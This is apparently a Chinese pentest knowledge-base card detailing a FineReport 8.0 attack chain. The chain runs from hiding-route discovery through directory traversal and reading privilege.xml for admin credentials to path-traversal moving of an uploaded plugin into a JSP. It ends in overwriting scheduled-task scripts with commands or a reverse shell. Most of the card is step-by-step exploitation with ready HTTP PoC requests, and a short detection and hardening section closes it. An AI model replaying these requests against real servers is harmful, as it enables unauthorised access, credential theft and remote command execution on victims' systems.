---
id: web-java-component-finereport-8-directory-listing-plugin-move-scheduled-task-rce
title: FineReport 8.0 组合利用：fs_remote_design 目录遍历 + 插件上传 manual_backup 路径移动 + 计划任务命令执行
type: scenario
domain: web
path: web/java/component
technique: finereport-directory-listing-plugin-move-scheduled-task-rce
aliases:
- 帆软目录遍历
- fs_remote_design design_list_file
- FineReport manual_backup 移动插件
- FrServer edit_backup 路径穿越
- FineReport 计划任务 getshell
- 双斜杠 WebReport 隐藏系统
tags:
- java
- finereport
- directory-traversal
- plugin-upload
- path-traversal
- scheduled-task
- command-execution
- cms
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
affected_versions: FineReport 8.0（releaseVersion 8.0.0）
verification:
  verified_by: verifier-V838
  verified_at: '2026-11-16T01:49:25+08:00'
  notes: 已对照原文（xz.aliyun.com/news/10442）与9张图逐张核对：图01/02 浏览器标签 logo 由厂商变为帆软 logo；图03 /WebReport/ 404；图04 //WebReport/ReportServer 命中帆软报表服务器首页；图05 fs_remote_design&design_list_file 列目录回显 <NODES releaseVersion="8.0.0">；图06 get_geo_json 读 privilege.xml（rootManagerName(rootManagerPassword 密文、fsSystemManagerPassSet=true）；图07 列目录可见计划任务脚本（../tmp/2、.nslookup、ping 被红框标出）；图08 GitHub 泄露配置 smtp.ym.163.com + mail.password；图09 163 企业邮箱。卡片目录遍历/读文件/插件上传 manual_backup 的 oldname=../../plugins/plugin-com.fr.plugin.external&newname=../../../data.jsp 路径穿越/仅 ReportServer 映射导致 JSP 404/改计划任务验证命令执行等 PoC 与原文逐字一致。原文明确『判断出版本为8.0/这个版本是存在漏洞的』且截图 releaseVersion=8.0.0，按规则 set-versions『FineReport 8.0（releaseVersion 8.0.0）』（staging 同步）。合并项复核：get_geo_json 解密与现有卡 web-java-component-finereport-getgeojson-privilegexml-password-decrypt 同链、邮箱→VPN 与 pentest-initial-access-mailbox-it-notice-vpn-default-password 同链（草稿已 reject），跳过正确。dedup 仅自匹配，候选均 related/new；dup-scan 无涉及 pair。未验证点：未复现。
---

## 一句话结论

FineReport 8.0 的 `ReportServer?op=fs_remote_design&cmd=design_list_file&file_path=../..` 可在未授权/低权情况下遍历服务器目录；结合 `get_geo_json` 读 `privilege.xml` 解出管理员口令进入后台后，上传插件会落在 `WEB-INF/plugins`，再用 `op=fr_server&cmd=manual_backup` 的 `edit_backup` 把插件文件 `../../plugins/...` 移动到 Web 可访问路径（`newname` 路径穿越）；若只有 `ReportServer` 被反向代理映射导致 JSP 404，可用目录遍历定位计划任务目录并替换脚本内容，实现命令执行。

## 原理

- **隐藏实例发现**：站点浏览器标签 logo 从厂商 logo 变成帆软 logo，说明同 host 下部署了 FineReport；直接访问 `/WebReport/` 返回 404，但 `//WebReport/ReportServer`（双斜杠）能命中，说明反向代理只映射了 ReportServer 路由，双斜杠可绕过路径匹配/命中不同后端。
- **目录遍历**：`op=fs_remote_design&cmd=design_list_file` 的 `file_path` 直接作为目录传给文件列表逻辑，`../..` 可上跳；参数中的 `currentUserName=admin&currentUserId=1` 用于满足该操作的上下文校验。可列出部署目录、计划任务目录与 Web 根。
- **凭据获取**：`op=chart&cmd=get_geo_json&resourcepath=privilege.xml` 读取超管用户名与 XOR 掩码口令密文，离线解密后登录数据决策系统后台（详见关联卡）。
- **插件上传与路径穿越移动**：后台上传的插件默认位于 `WEB-INF/plugins/`，JSP 无法直接访问；`op=fr_server&cmd=manual_backup` 的 `optype=edit_backup` 用 `oldname`/`newname` 重命名备份文件，未限制 `../`，可把 `../../plugins/plugin-com.fr.plugin.external` 移动到 `../../../data.jsp` 等 Web 路径。若反代只映射 `ReportServer`，移动到 `WebReport/` 下的 JSP 仍 404，说明「文件已落地但路由不可达」。
- **计划任务回退**：已有目录遍历 + 文件读取 + 文件移动能力时，读取计划任务目录里已有脚本，把反弹 shell/写文件命令替换进去；计划任务触发即执行。原文用写入文件验证了命令执行（目标不出网或命令被拦截，未收到反弹 shell）。
- **成立条件**：FineReport 8.0 未修复 `fs_remote_design` 目录遍历与 `manual_backup` 路径穿越；后台可登录（读配置解密码或默认口令）；插件上传可用；文件系统可写。

## 触发条件

- 目标暴露 FineReport `ReportServer`（可能藏在二级路径/双斜杠后），版本为存在目录遍历与 `manual_backup` 路径穿越的版本（原文为 8.0）。
- `op=fs_remote_design` 无需有效会话或仅需伪造的 `currentUserName/currentUserId`。
- 可读取 `privilege.xml` 并解密管理员口令，或已有后台账号。
- 插件上传功能可用，`WEB-INF`/备份目录可写；存在可写计划任务目录或可访问的 Web 路径。
- 若目标不出网，反弹 shell 可能失败，但写文件/命令执行仍可验证。

## 利用步骤

1. 发现隐藏实例：对比浏览器标签 logo/favicon 变化，猜测同 host 有帆软；对 `/WebReport/`、`/WebReport/ReportServer`、`//WebReport/ReportServer` 逐个尝试，确认版本。
2. 目录遍历：`GET /WebReport/ReportServer?op=fs_remote_design&cmd=design_list_file&file_path=../..&currentUserName=admin&currentUserId=1&isWebReport=true`，列出目录结构，定位 `WEB-INF`、插件目录、计划任务目录、Web 根。
3. 读配置拿口令：`op=chart&cmd=get_geo_json&resourcepath=privilege.xml`，解密 `rootManagerPassword`，登录后台。
4. 上传插件：后台上传自定义插件（或已有插件文件），确认落地在 `WEB-INF/plugins/`。
5. 路径穿越移动：POST `op=fr_server&cmd=manual_backup`，`optype=edit_backup&oldname=../../plugins/<插件文件>&newname=../../<目标>.jsp&serverID=`，把 JSP 移到 Web 路径；访问验证是否可解析（若 404 说明路由未映射）。
6. 路由不可达时改计划任务：用目录遍历读取已有计划任务脚本路径与内容，把命令（如 `cmd /c whoami > C:\1.txt` 或反弹 shell）替换进去，等待触发并验证结果。
7. 清理移动的文件与修改的计划任务。

## PoC

```http
# 目录遍历
GET /WebReport/ReportServer?op=fs_remote_design&cmd=design_list_file&file_path=../..&currentUserName=admin&currentUserId=1&isWebReport=true HTTP/1.1
Host: target:444

# 读取超管配置（口令解密见关联卡）
GET /WebReport/ReportServer?op=chart&cmd=get_geo_json&resourcepath=privilege.xml HTTP/1.1
Host: target:444
```

```http
# 插件路径穿越移动：WEB-INF/plugins -> WebReport/data.jsp
POST /WebReport/ReportServer?op=fr_server&cmd=manual_backup HTTP/1.1
Host: target:444
Content-Type: application/x-www-form-urlencoded; charset=UTF-8

optype=edit_backup&oldname=../../plugins/plugin-com.fr.plugin.external&newname=../../../data.jsp&serverID=
```

说明：原文在本地验证过移动步骤；目标环境访问 `WebReport/data.jsp` 返回 404（仅 ReportServer 被映射），最终改走计划任务替换验证命令执行。

## 变体与关联

- [[web-java-component-finereport-getgeojson-privilegexml-password-decrypt]]：同链的任意文件读取与 rootManagerPassword 解密部分，本卡补充目录遍历、插件移动与计划任务执行。
- [[web-java-component-finereport-reportserver-hsql-param-rce]]：另一条 FineReport 无会话 RCE（HSQL 参数注入），可作为目录/插件路线被修复时的替代。
- 变体：`manual_backup` 的 `oldname`/`newname` 可换成其他相对路径，把任意可写文件移动到 Web 路径；也可用于覆盖已有文件。
- 变体：计划任务目录存在时，替换脚本内容比等待上传插件解析更可靠；Windows 下可写 `.bat`/`.ps1`。
- 边界：目录遍历被修复、后台口令解密失败/口令已改、插件上传被禁、备份 rename 做了路径校验、计划任务目录不可写、反向代理只映射 ReportServer 且无其他可执行路径时失效。

## 检测与防御

- **修复/升级**：升级 FineReport 修复 `fs_remote_design` 目录遍历与 `manual_backup` 路径穿越；限制 `file_path`、`oldname`/`newname` 只能位于受控目录。
- **加固**：修改 rootManager 默认/弱口令；ReportServer 管理端仅内网或加认证；插件目录与备份目录最小权限；Web 路径不可由备份操作写入脚本。
- **检测**：`fs_remote_design`/`design_list_file` 参数含 `../`；`get_geo_json&resourcepath=privilege.xml`；`manual_backup` 的 `oldname`/`newname` 含 `..`；计划任务脚本被修改；Web 目录出现新 JSP；相关请求后紧跟命令执行或文件写入痕迹。
- **防御**：WAF 拦截参数中的路径分隔符；监控 FineReport 日志与文件完整性；删除不需要的插件与默认账号。
